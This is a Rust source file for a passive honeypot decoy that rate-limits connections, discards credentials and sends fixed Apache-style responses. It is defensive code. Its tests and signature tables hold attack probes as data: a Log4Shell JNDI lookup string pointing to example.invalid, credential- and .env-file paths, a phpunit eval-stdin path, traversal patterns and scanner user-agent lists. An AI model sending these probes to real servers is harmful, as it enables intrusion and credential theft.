#![forbid(unsafe_code)]

//! Small passive decoys. They never authenticate, fetch attacker URLs, execute
//! commands, or retain request bodies, credentials, cookies, or authorization.

use anyhow::{bail, Context, Result};
use sentinel_core::{
    inspect_http, BoundedStr, Event, EventKind, HoneypotConfig, HoneypotProtocol, HttpEvidence,
    HttpMeta, Service,
};
use std::{
    collections::HashMap,
    net::{IpAddr, SocketAddr},
    sync::{
        atomic::{AtomicU64, Ordering},
        Arc, Mutex, Weak,
    },
    time::{Duration, Instant},
};
use tokio::{
    io::{AsyncReadExt, AsyncWriteExt},
    net::{TcpListener, TcpStream},
    sync::{mpsc, OwnedSemaphorePermit, Semaphore},
    task::JoinSet,
};
use tokio_util::sync::CancellationToken;

const GLOBAL_CONNECTION_CAP: usize = 1024;
const MAX_LISTENERS: usize = 32;
const MAX_HEADER_COUNT: usize = 64;
const SOURCE_IDLE_TTL: Duration = Duration::from_secs(60);
const TOKEN_UNIT: u64 = 1_000_000_000;
const APACHE_IDENTITY: &str = "Apache/2.2.22 (Unix)";

#[derive(Default)]
pub struct HoneypotStats {
    pub accepted: AtomicU64,
    pub refused_capacity: AtomicU64,
    pub events_dropped: AtomicU64,
    pub timed_out: AtomicU64,
    pub oversized: AtomicU64,
    pub refused_rate_limit: AtomicU64,
    pub refused_source_cache: AtomicU64,
    pub active_connections: AtomicU64,
    pub peak_connections: AtomicU64,
    pub tracked_sources: AtomicU64,
}

pub struct BoundHoneypot {
    listener: TcpListener,
    config: HoneypotConfig,
    local: SocketAddr,
    global: Arc<Semaphore>,
    stats: Arc<HoneypotStats>,
    admission: Arc<Mutex<Admission>>,
}

struct Bucket {
    balance: u64,
    last: Instant,
    rate: u64,
}
impl Bucket {
    fn new(rate: usize, now: Instant) -> Self {
        Self {
            balance: rate as u64 * TOKEN_UNIT,
            last: now,
            rate: rate as u64,
        }
    }
    fn refill(&mut self, now: Instant) {
        let elapsed = now
            .saturating_duration_since(self.last)
            .as_nanos()
            .min(TOKEN_UNIT as u128) as u64;
        self.balance = self
            .balance
            .saturating_add(elapsed.saturating_mul(self.rate))
            .min(self.rate * TOKEN_UNIT);
        self.last = now;
    }
    fn available(&self) -> bool {
        self.balance >= TOKEN_UNIT
    }
    fn consume(&mut self) {
        self.balance -= TOKEN_UNIT;
    }
}
struct Source {
    active: usize,
    bucket: Bucket,
    last_seen: Instant,
}
struct Admission {
    global: Bucket,
    sources: HashMap<IpAddr, Source>,
    max_sources: usize,
    per_source_active: usize,
    per_source_rate: usize,
    last_gc: Instant,
    stats: Vec<Weak<HoneypotStats>>,
}
enum Refusal {
    Capacity,
    Rate,
    SourceCache,
}
struct AdmissionPermit {
    state: Arc<Mutex<Admission>>,
    source: IpAddr,
    stats: Arc<HoneypotStats>,
}
impl Drop for AdmissionPermit {
    fn drop(&mut self) {
        if let Ok(mut state) = self.state.lock() {
            if let Some(source) = state.sources.get_mut(&self.source) {
                source.active = source.active.saturating_sub(1);
            }
        }
        self.stats
            .active_connections
            .fetch_sub(1, Ordering::Relaxed);
    }
}
impl Admission {
    fn from_configs(configs: &[HoneypotConfig]) -> Self {
        let now = Instant::now();
        Self {
            global: Bucket::new(
                configs
                    .iter()
                    .map(|c| c.max_new_connections_per_sec)
                    .min()
                    .unwrap_or(2000),
                now,
            ),
            sources: HashMap::new(),
            max_sources: configs
                .iter()
                .map(|c| c.max_tracked_sources)
                .min()
                .unwrap_or(4096),
            per_source_active: configs
                .iter()
                .map(|c| c.max_connections_per_source)
                .min()
                .unwrap_or(16),
            per_source_rate: configs
                .iter()
                .map(|c| c.max_new_connections_per_source_per_sec)
                .min()
                .unwrap_or(100),
            last_gc: now,
            stats: vec![],
        }
    }
    fn acquire(&mut self, source: IpAddr, now: Instant) -> std::result::Result<(), Refusal> {
        self.global.refill(now);
        if !self.global.available() {
            return Err(Refusal::Rate);
        }
        if now.saturating_duration_since(self.last_gc) >= Duration::from_secs(1) {
            self.sources.retain(|_, state| {
                state.active > 0 || now.saturating_duration_since(state.last_seen) < SOURCE_IDLE_TTL
            });
            self.last_gc = now;
        }
        if !self.sources.contains_key(&source) && self.sources.len() >= self.max_sources {
            return Err(Refusal::SourceCache);
        }
        let state = self.sources.entry(source).or_insert_with(|| Source {
            active: 0,
            bucket: Bucket::new(self.per_source_rate, now),
            last_seen: now,
        });
        state.last_seen = now;
        state.bucket.refill(now);
        if state.active >= self.per_source_active {
            return Err(Refusal::Capacity);
        }
        if !state.bucket.available() {
            return Err(Refusal::Rate);
        }
        // Rejected attempts from one source cannot consume every global token.
        state.bucket.consume();
        self.global.consume();
        state.active += 1;
        Ok(())
    }
}

fn admit(
    state: &Arc<Mutex<Admission>>,
    source: IpAddr,
    stats: &Arc<HoneypotStats>,
) -> std::result::Result<AdmissionPermit, Refusal> {
    let source = sentinel_core::canonical_ip(source);
    let mut locked = state.lock().map_err(|_| Refusal::Capacity)?;
    let before = locked.sources.len();
    let result = locked.acquire(source, Instant::now());
    if before != locked.sources.len() {
        for weak in &locked.stats {
            if let Some(stats) = weak.upgrade() {
                stats
                    .tracked_sources
                    .store(locked.sources.len() as u64, Ordering::Relaxed);
            }
        }
    }
    result?;
    let active = stats.active_connections.fetch_add(1, Ordering::Relaxed) + 1;
    stats.peak_connections.fetch_max(active, Ordering::Relaxed);
    Ok(AdmissionPermit {
        state: state.clone(),
        source,
        stats: stats.clone(),
    })
}

/// Prebind every configured listener, or return an error without starting any.
/// Total live sessions across all returned listeners cannot exceed 1,024.
pub async fn bind_all(configs: &[HoneypotConfig]) -> Result<Vec<BoundHoneypot>> {
    if configs.len() > MAX_LISTENERS {
        bail!("at most {MAX_LISTENERS} honeypot listeners are allowed");
    }
    let global = Arc::new(Semaphore::new(GLOBAL_CONNECTION_CAP));
    for config in configs {
        validate(config)?;
    }
    let admission = Arc::new(Mutex::new(Admission::from_configs(configs)));
    let mut bound = Vec::with_capacity(configs.len());
    for config in configs {
        validate(config)?;
        let listener = TcpListener::bind(config.bind)
            .await
            .with_context(|| format!("binding honeypot {} to {}", config.name, config.bind))?;
        let local = listener.local_addr()?;
        let stats = Arc::new(HoneypotStats::default());
        admission
            .lock()
            .map_err(|_| anyhow::anyhow!("admission state poisoned"))?
            .stats
            .push(Arc::downgrade(&stats));
        bound.push(BoundHoneypot {
            listener,
            config: config.clone(),
            local,
            global: global.clone(),
            stats,
            admission: admission.clone(),
        });
    }
    Ok(bound)
}

fn validate(config: &HoneypotConfig) -> Result<()> {
    if !config.bind.ip().is_loopback() && !config.public_bind {
        bail!(
            "honeypot {}: non-loopback bind requires public_bind = true",
            config.name
        );
    }
    if !(1..=1024).contains(&config.max_connections) {
        bail!("honeypot max_connections must be 1..=1024");
    }
    if !(1..=1024).contains(&config.max_connections_per_source)
        || !(1..=100_000).contains(&config.max_new_connections_per_sec)
        || !(1..=10_000).contains(&config.max_new_connections_per_source_per_sec)
        || !(1..=65_536).contains(&config.max_tracked_sources)
    {
        bail!("honeypot source/rate limits outside bounded range");
    }
    if !(100..=30_000).contains(&config.read_timeout_ms) {
        bail!("honeypot read_timeout_ms must be 100..=30000");
    }
    if !(512..=65_536).contains(&config.max_bytes) {
        bail!("honeypot max_bytes must be 512..=65536");
    }
    if config.name.is_empty() || config.name.len() > 64 {
        bail!("honeypot name must be 1..=64 bytes");
    }
    if config.banner.len() > 256 || config.banner.contains('\0') {
        bail!("honeypot banner must be at most 256 bytes and contain no NUL");
    }
    Ok(())
}

impl BoundHoneypot {
    pub fn local_addr(&self) -> SocketAddr {
        self.local
    }
    pub fn stats(&self) -> Arc<HoneypotStats> {
        self.stats.clone()
    }

    /// Drains all connection tasks on shutdown. An overloaded event queue drops
    /// telemetry and increments a counter instead of stalling decoy sessions.
    pub async fn run(self, tx: mpsc::Sender<Event>, shutdown: CancellationToken) -> Result<()> {
        let local_capacity = Arc::new(Semaphore::new(self.config.max_connections));
        let config = Arc::new(self.config);
        let mut clients = JoinSet::new();
        let outcome = loop {
            tokio::select! {
                biased;
                _ = shutdown.cancelled() => break Ok(()),
                Some(_) = clients.join_next(), if !clients.is_empty() => {},
                accepted = self.listener.accept() => {
                    let (socket, peer) = match accepted {
                        Ok(pair) => pair,
                        Err(error) => break Err(error.into()),
                    };
                    let permits = local_capacity.clone().try_acquire_owned().ok()
                        .zip(self.global.clone().try_acquire_owned().ok());
                    let Some(permits) = permits else {
                        self.stats.refused_capacity.fetch_add(1, Ordering::Relaxed);
                        drop(socket);
                        continue;
                    };
                    let admission=match admit(&self.admission,peer.ip(),&self.stats) {
                        Ok(permit)=>permit,
                        Err(reason)=>{
                            match reason {Refusal::Capacity=>{self.stats.refused_capacity.fetch_add(1,Ordering::Relaxed);},Refusal::Rate=>{self.stats.refused_rate_limit.fetch_add(1,Ordering::Relaxed);},Refusal::SourceCache=>{self.stats.refused_source_cache.fetch_add(1,Ordering::Relaxed);}}
                            drop(socket);continue;
                        }
                    };
                    self.stats.accepted.fetch_add(1, Ordering::Relaxed);
                    let config = config.clone();
                    let stats = self.stats.clone();
                    let tx = tx.clone();
                    let port = self.local.port();
                    clients.spawn(async move {
                        handle_session(socket, peer, port, config, tx, stats, (permits,admission)).await;
                    });
                }
            }
        };
        clients.abort_all();
        while clients.join_next().await.is_some() {}
        outcome
    }
}

async fn handle_session(
    mut socket: TcpStream,
    peer: SocketAddr,
    port: u16,
    config: Arc<HoneypotConfig>,
    tx: mpsc::Sender<Event>,
    stats: Arc<HoneypotStats>,
    _permits: (
        (OwnedSemaphorePermit, OwnedSemaphorePermit),
        AdmissionPermit,
    ),
) {
    let deadline = Duration::from_millis(config.read_timeout_ms);
    let result = tokio::time::timeout(deadline, async {
        match config.protocol {
            HoneypotProtocol::Http => serve_http(&mut socket, &config, peer, port).await,
            HoneypotProtocol::Banner => serve_banner(&mut socket, &config, peer, port).await,
        }
    })
    .await;
    let event = match result {
        Ok(Ok(event)) => event,
        Ok(Err(_)) => touch(
            &config,
            peer,
            port,
            "connection closed or invalid transport",
        ),
        Err(_) => {
            stats.timed_out.fetch_add(1, Ordering::Relaxed);
            touch(&config, peer, port, "session deadline exceeded")
        }
    };
    if event
        .http
        .as_ref()
        .is_some_and(|http| matches!(http.status, 413 | 431))
    {
        stats.oversized.fetch_add(1, Ordering::Relaxed);
    }
    if tx.try_send(event).is_err() {
        stats.events_dropped.fetch_add(1, Ordering::Relaxed);
    }
}

fn touch(config: &HoneypotConfig, peer: SocketAddr, port: u16, summary: &str) -> Event {
    let mut event = Event::new(
        format!("honeypot:{}", config.name),
        Service::Honeypot,
        EventKind::HoneypotTouch,
        Some(peer.ip()),
    );
    event.verified_src = true;
    event.dst_port = Some(port);
    event.raw = BoundedStr::new(summary);
    event
}

async fn serve_banner(
    socket: &mut TcpStream,
    config: &HoneypotConfig,
    peer: SocketAddr,
    port: u16,
) -> Result<Event> {
    let banner = BoundedStr::<256>::new(&config.banner);
    socket.write_all(banner.as_str().as_bytes()).await?;
    socket.write_all(b"\r\n").await?;
    let mut buf = vec![0u8; config.max_bytes];
    let read = socket.read(&mut buf).await?;
    // Protocol payload is deliberately discarded, including credentials.
    let mut event = touch(
        config,
        peer,
        port,
        &format!("banner decoy received {read} bytes; payload discarded"),
    );
    event.kind = EventKind::HoneypotTouch;
    socket.shutdown().await?;
    Ok(event)
}

#[derive(Debug)]
struct Request {
    method: String,
    path: String,
    user_agent: String,
    evidence: HttpEvidence,
    auth_attempt: bool,
    body_len: usize,
}

async fn serve_http(
    socket: &mut TcpStream,
    config: &HoneypotConfig,
    peer: SocketAddr,
    port: u16,
) -> Result<Event> {
    let mut bytes = Vec::with_capacity(config.max_bytes.min(4096));
    let mut chunk = [0u8; 1024];
    let mut scanned = 0;
    let parsed = loop {
        if let Some(end) = bytes[scanned..]
            .windows(4)
            .position(|part| part == b"\r\n\r\n")
            .map(|offset| scanned + offset)
        {
            let head_end = end + 4;
            match parse_request(&bytes[..end]) {
                Ok(request) => {
                    if request.body_len > config.max_bytes - head_end {
                        break Err(413);
                    }
                    let total = head_end + request.body_len;
                    while bytes.len() < total {
                        let capacity = (total - bytes.len()).min(chunk.len());
                        let count = socket.read(&mut chunk[..capacity]).await?;
                        if count == 0 {
                            bail!("incomplete request body");
                        }
                        bytes.extend_from_slice(&chunk[..count]);
                    }
                    break Ok(request);
                }
                Err(status) => break Err(status),
            }
        }
        scanned = bytes.len().saturating_sub(3);
        if bytes.len() == config.max_bytes {
            break Err(431);
        }
        let capacity = (config.max_bytes - bytes.len()).min(chunk.len());
        let count = socket.read(&mut chunk[..capacity]).await?;
        if count == 0 {
            bail!("incomplete request headers");
        }
        bytes.extend_from_slice(&chunk[..count]);
    };
    let (status, method, path, user_agent, evidence, auth_attempt) = match parsed {
        Ok(request) => (
            if request.auth_attempt {
                401
            } else if request.path == "/" && matches!(request.method.as_str(), "GET" | "HEAD") {
                200
            } else {
                404
            },
            request.method,
            request.path,
            request.user_agent,
            Some(request.evidence),
            request.auth_attempt,
        ),
        Err(status) => (
            status,
            String::new(),
            "/".into(),
            String::new(),
            None,
            false,
        ),
    };
    // Only constant responses are written. Attacker input is never reflected.
    let response = apache_response(status, method == "HEAD");
    // A scanner may reset immediately after sending a complete request. Preserve
    // the evidence even if writing our response fails.
    let _ = socket.write_all(&response).await;
    let _ = socket.shutdown().await;
    let mut event = touch(
        config,
        peer,
        port,
        "HTTP decoy request; body, query, credentials and sensitive headers discarded",
    );
    event.kind = if auth_attempt {
        EventKind::AuthFail
    } else {
        EventKind::HoneypotTouch
    };
    event.http = Some(HttpMeta {
        method: BoundedStr::new(&method),
        path: BoundedStr::new(&path),
        status,
        user_agent: BoundedStr::new(&user_agent),
        evidence,
    });
    Ok(event)
}

fn apache_response(status: u16, head: bool) -> Vec<u8> {
    let (reason,message)=match status {
        200=>("OK","<h1>It works!</h1><p>This is the default web page for this server.</p>"),
        400=>("Bad Request","<h1>Bad Request</h1><p>Your browser sent a request that this server could not understand.</p>"),
        401=>("Authorization Required","<h1>Authorization Required</h1><p>This server could not verify that you are authorized to access the document requested.</p>"),
        413=>("Request Entity Too Large","<h1>Request Entity Too Large</h1><p>The requested resource does not allow request data of this size.</p>"),
        429=>("Too Many Requests","<h1>Too Many Requests</h1><p>The server is temporarily unable to service your request.</p>"),
        431=>("Request Header Fields Too Large","<h1>Request Header Fields Too Large</h1><p>The request header fields are too large for this server.</p>"),
        503=>("Service Unavailable","<h1>Service Unavailable</h1><p>The server is temporarily unable to service your request.</p>"),
        _=>("Not Found","<h1>Not Found</h1><p>The requested URL was not found on this server.</p>"),
    };
    let body=format!("<!DOCTYPE HTML PUBLIC \"-//IETF//DTD HTML 2.0//EN\">\n<html><head><title>{status} {reason}</title></head><body>\n{message}\n<hr><address>{APACHE_IDENTITY} Server at localhost Port 80</address>\n</body></html>\n");
    let header=format!("HTTP/1.1 {status} {reason}\r\nServer: {APACHE_IDENTITY}\r\nContent-Length: {}\r\nContent-Type: text/html; charset=iso-8859-1\r\nConnection: close\r\n\r\n",body.len());
    let mut response = header.into_bytes();
    if !head {
        response.extend_from_slice(body.as_bytes());
    }
    response
}

fn parse_request(bytes: &[u8]) -> std::result::Result<Request, u16> {
    let text = std::str::from_utf8(bytes).map_err(|_| 400u16)?;
    let mut lines = text.split("\r\n");
    let first = lines.next().ok_or(400u16)?;
    let mut parts = first.split(' ');
    let method = parts.next().ok_or(400u16)?;
    let target = parts.next().ok_or(400u16)?;
    let version = parts.next().ok_or(400u16)?;
    if parts.next().is_some()
        || !matches!(version, "HTTP/1.0" | "HTTP/1.1")
        || method.is_empty()
        || method.len() > 16
        || !method.bytes().all(|b| b.is_ascii_uppercase())
        || !target.starts_with('/')
        || target.bytes().any(|b| b.is_ascii_control())
    {
        return Err(400);
    }
    let path = target.split(['?', '#']).next().unwrap_or("/");
    let mut user_agent = "";
    let mut content_length = None;
    let mut auth_header = false;
    for (index, line) in lines.enumerate() {
        if index >= MAX_HEADER_COUNT {
            return Err(431);
        }
        let (name, value) = line.split_once(':').ok_or(400u16)?;
        if name.is_empty()
            || !name.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-')
            || value.chars().any(|c| c.is_control() && c != '\t')
        {
            return Err(400);
        }
        let value = value.trim();
        if name.eq_ignore_ascii_case("content-length") {
            if content_length.is_some()
                || value.is_empty()
                || !value.bytes().all(|b| b.is_ascii_digit())
            {
                return Err(400);
            }
            content_length = Some(value.parse::<usize>().map_err(|_| 413u16)?);
        } else if name.eq_ignore_ascii_case("transfer-encoding") {
            return Err(400);
        } else if name.eq_ignore_ascii_case("user-agent") {
            user_agent = value;
        } else if name.eq_ignore_ascii_case("authorization") {
            auth_header = true;
        }
    }
    // All authentication always fails. No submitted username or secret survives.
    let lower_path = path.to_ascii_lowercase();
    let auth_attempt = auth_header
        || (method == "POST"
            && ["login", "signin", "auth", "session", "admin"]
                .iter()
                .any(|part| lower_path.contains(part)));
    let method = if [
        "GET", "POST", "HEAD", "PUT", "DELETE", "OPTIONS", "PATCH", "CONNECT", "TRACE",
    ]
    .contains(&method)
    {
        method
    } else {
        "OTHER"
    };
    Ok(Request {
        method: method.into(),
        path: path_signature(path).into(),
        user_agent: agent_signature(user_agent).into(),
        evidence: inspect_http(target, user_agent),
        auth_attempt,
        body_len: content_length.unwrap_or(0),
    })
}

// Store only canonical signatures, not arbitrary header/path text that could
// itself contain a password. Unknown traffic is still counted and correlated by
// peer, port, method, outcome and time. Extend these signatures with reviewed
// constants when investigating new campaigns.
fn path_signature(path: &str) -> &'static str {
    let path = path.to_ascii_lowercase();
    if path.contains("../") || path.contains("/etc/passwd") {
        return "/[path-traversal]";
    }
    for (pattern, signature) in [
        ("/.git", "/.git"),
        ("/wp-login.php", "/wp-login.php"),
        ("/wp-admin", "/wp-admin"),
        ("/xmlrpc.php", "/xmlrpc.php"),
        ("/phpmyadmin", "/phpmyadmin"),
        ("/server-status", "/server-status"),
        ("/login", "/login"),
        ("/signin", "/signin"),
        ("/auth", "/auth"),
        ("/session", "/session"),
        ("/admin", "/admin"),
        ("/actuator", "/actuator"),
    ] {
        if path.contains(pattern) {
            return signature;
        }
    }
    // Retain the historical safe label for actual environment-file probes,
    // without turning ordinary /.envoy paths into exploit findings.
    if path
        .split('/')
        .any(|part| part == ".env" || part.starts_with(".env."))
    {
        return "/.env";
    }
    if path == "/" {
        "/"
    } else {
        "/[other]"
    }
}

fn agent_signature(agent: &str) -> &'static str {
    let agent = agent.to_ascii_lowercase();
    for (pattern, signature) in [
        ("sqlmap", "sqlmap"),
        ("nikto", "nikto"),
        ("nmap", "nmap"),
        ("masscan", "masscan"),
        ("zgrab", "zgrab"),
        ("curl", "curl"),
        ("wget", "wget"),
        ("python-requests", "python-requests"),
        ("python-urllib", "python-urllib"),
        ("go-http-client", "go-http-client"),
        ("mozilla", "browser"),
    ] {
        if agent.contains(pattern) {
            return signature;
        }
    }
    if agent.is_empty() {
        ""
    } else {
        "other"
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    async fn http_event_from_wire(target: &str, agent: &str) -> Event {
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let address = listener.local_addr().unwrap();
        let server = tokio::spawn(async move {
            let (mut socket, _) = listener.accept().await.unwrap();
            serve_http(
                &mut socket,
                &HoneypotConfig::default(),
                "198.51.100.90:45000".parse().unwrap(),
                address.port(),
            )
            .await
            .unwrap()
        });
        let mut socket = TcpStream::connect(address).await.unwrap();
        let request =
            format!("GET {target} HTTP/1.1\r\nHost: localhost\r\nUser-Agent: {agent}\r\n\r\n");
        socket.write_all(request.as_bytes()).await.unwrap();
        let mut response = Vec::new();
        socket.read_to_end(&mut response).await.unwrap();
        assert!(String::from_utf8_lossy(&response).contains("Server: Apache/2.2.22 (Unix)"));
        server.await.unwrap()
    }

    #[tokio::test]
    async fn redacted_wire_probes_preserve_signature_evidence() {
        let cfg = sentinel_core::Config::default();
        let mut detector = sentinel_detect::Detector::new(&cfg);
        for target in [
            "/actuator/env",
            "/.aws/credentials",
            "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
            "/%252eenv",
            "/search?q=${${::-j}${::-n}${::-d}${::-i}:ldap://example.invalid/x}",
        ] {
            let event = http_event_from_wire(target, "browser").await;
            let finding = detector.evaluate(&event, 0);
            assert!(
                finding.rules.iter().any(|rule| rule == "http_exploit_path"),
                "missed {target}"
            );
            let serialized = serde_json::to_string(&event).unwrap();
            assert!(!serialized.contains("example.invalid"));
        }
        for agent in ["nuclei", "wpscan", "dirbuster", "gobuster"] {
            let event = http_event_from_wire("/", agent).await;
            assert_eq!(event.http.as_ref().unwrap().user_agent.as_str(), "other");
            let finding = detector.evaluate(&event, 1);
            assert!(finding
                .rules
                .iter()
                .any(|rule| rule == "scanner_user_agent"));
        }
        let event = http_event_from_wire(
            "/",
            "${${lower:j}${lower:n}${lower:d}${lower:i}:ldap://example.invalid}",
        )
        .await;
        assert!(detector
            .evaluate(&event, 2)
            .rules
            .iter()
            .any(|rule| rule == "http_exploit_path"));
    }

    #[tokio::test]
    async fn distinct_wire_paths_are_counted_without_retaining_them() {
        let cfg = sentinel_core::Config::default();
        let mut detector = sentinel_detect::Detector::new(&cfg);
        let mut last = sentinel_core::Finding::default();
        for n in 0..30 {
            let event = http_event_from_wire(
                &format!("/unique-probe-{n}?password=private-value"),
                "browser",
            )
            .await;
            assert_eq!(event.http.as_ref().unwrap().path.as_str(), "/[other]");
            let serialized = serde_json::to_string(&event).unwrap();
            assert!(!serialized.contains("unique-probe"));
            assert!(!serialized.contains("private-value"));
            last = detector.evaluate(&event, n);
        }
        assert!(last.rules.iter().any(|rule| rule == "http_scan"));
    }

    #[tokio::test]
    async fn ordinary_envoy_and_encoded_dot_paths_are_not_exploits() {
        let cfg = sentinel_core::Config::default();
        let mut detector = sentinel_detect::Detector::new(&cfg);
        for path in ["/.envoy/config", "/ordinary%2efile"] {
            let event = http_event_from_wire(path, "browser").await;
            let finding = detector.evaluate(&event, 0);
            assert!(!finding.rules.iter().any(|rule| rule == "http_exploit_path"));
        }
    }

    #[test]
    fn strict_framing_and_sensitive_field_removal() {
        let request = parse_request(b"POST /login?password=secret HTTP/1.1\r\nUser-Agent: scanner\r\nAuthorization: Basic secret\r\nCookie: token=secret\r\nContent-Length: 4").unwrap();
        assert_eq!(request.path, "/login");
        assert_eq!(request.user_agent, "other");
        assert!(request.auth_attempt);
        assert_eq!(request.body_len, 4);
        assert!(!format!("{request:?}").contains("secret"));
        for request in [
            "POST /login HTTP/1.1\r\nContent-Length: 1\r\nContent-Length: 2",
            "POST /login HTTP/1.1\r\nTransfer-Encoding: chunked",
            "GET http://localhost/ HTTP/1.1",
            "GET / HTTP/1.1\r\n Bad: header",
            "GET / HTTP/1.1\r\nContent-Length: -1",
            "GET / HTTP/1.1\r\nUser-Agent: a\0b",
        ] {
            assert!(
                parse_request(request.as_bytes()).is_err(),
                "accepted {request:?}"
            );
        }
    }

    #[test]
    fn every_http_response_has_the_constant_apache_identity_and_safe_length() {
        for status in [200, 400, 401, 404, 413, 429, 431, 503] {
            let response = apache_response(status, false);
            assert!(response.len() < 1024);
            let text = std::str::from_utf8(&response).unwrap();
            assert!(text.contains("\r\nServer: Apache/2.2.22 (Unix)\r\n"));
            assert!(text.contains("<address>Apache/2.2.22 (Unix)"));
            let (headers, body) = text.split_once("\r\n\r\n").unwrap();
            let length: usize = headers
                .lines()
                .find_map(|line| line.strip_prefix("Content-Length: "))
                .unwrap()
                .parse()
                .unwrap();
            assert_eq!(length, body.len());
            let head = apache_response(status, true);
            assert!(head.ends_with(b"\r\n\r\n"));
        }
    }

    #[test]
    fn source_rate_rejection_does_not_spend_global_tokens_and_time_refills() {
        let config = HoneypotConfig {
            max_new_connections_per_sec: 4,
            max_new_connections_per_source_per_sec: 1,
            max_connections_per_source: 10,
            ..Default::default()
        };
        let mut admission = Admission::from_configs(&[config]);
        let now = Instant::now();
        let attacker = "198.51.100.1".parse().unwrap();
        let legitimate = "198.51.100.2".parse().unwrap();
        assert!(admission.acquire(attacker, now).is_ok());
        for _ in 0..1000 {
            assert!(matches!(
                admission.acquire(attacker, now),
                Err(Refusal::Rate)
            ));
        }
        assert!(admission.acquire(legitimate, now).is_ok());
        assert!(admission
            .acquire(attacker, now + Duration::from_secs(1))
            .is_ok());
    }

    #[test]
    fn source_cache_is_bounded_and_active_entries_cannot_be_evicted() {
        let config = HoneypotConfig {
            max_tracked_sources: 4,
            max_new_connections_per_sec: 100000,
            max_new_connections_per_source_per_sec: 10000,
            ..Default::default()
        };
        let mut admission = Admission::from_configs(&[config]);
        let now = Instant::now();
        for value in 1..=4 {
            assert!(admission
                .acquire(
                    IpAddr::V4(std::net::Ipv4Addr::new(198, 51, 100, value)),
                    now
                )
                .is_ok());
        }
        for value in 0..100000u32 {
            let ip = IpAddr::V4(std::net::Ipv4Addr::from(
                0xcb007100u32.saturating_add(value),
            ));
            assert!(matches!(
                admission.acquire(ip, now),
                Err(Refusal::SourceCache)
            ));
        }
        assert_eq!(admission.sources.len(), 4);
        assert!(matches!(
            admission.acquire("192.0.2.1".parse().unwrap(), now + Duration::from_secs(61)),
            Err(Refusal::SourceCache)
        ));
        for state in admission.sources.values_mut() {
            state.active = 0;
        }
        assert!(admission
            .acquire("192.0.2.1".parse().unwrap(), now + Duration::from_secs(63))
            .is_ok());
        assert_eq!(admission.sources.len(), 1);
    }

    #[test]
    fn mapped_addresses_share_admission_and_drop_releases_source_capacity() {
        let config = HoneypotConfig {
            max_connections_per_source: 1,
            ..Default::default()
        };
        let state = Arc::new(Mutex::new(Admission::from_configs(&[config])));
        let stats = Arc::new(HoneypotStats::default());
        let permit = admit(&state, "198.51.100.7".parse().unwrap(), &stats)
            .ok()
            .unwrap();
        assert!(matches!(
            admit(&state, "::ffff:198.51.100.7".parse().unwrap(), &stats),
            Err(Refusal::Capacity)
        ));
        assert_eq!(state.lock().unwrap().sources.len(), 1);
        drop(permit);
        assert_eq!(stats.active_connections.load(Ordering::Relaxed), 0);
        let permit = admit(&state, "::ffff:198.51.100.7".parse().unwrap(), &stats)
            .ok()
            .unwrap();
        assert_eq!(state.lock().unwrap().sources.len(), 1);
        drop(permit);
    }
}
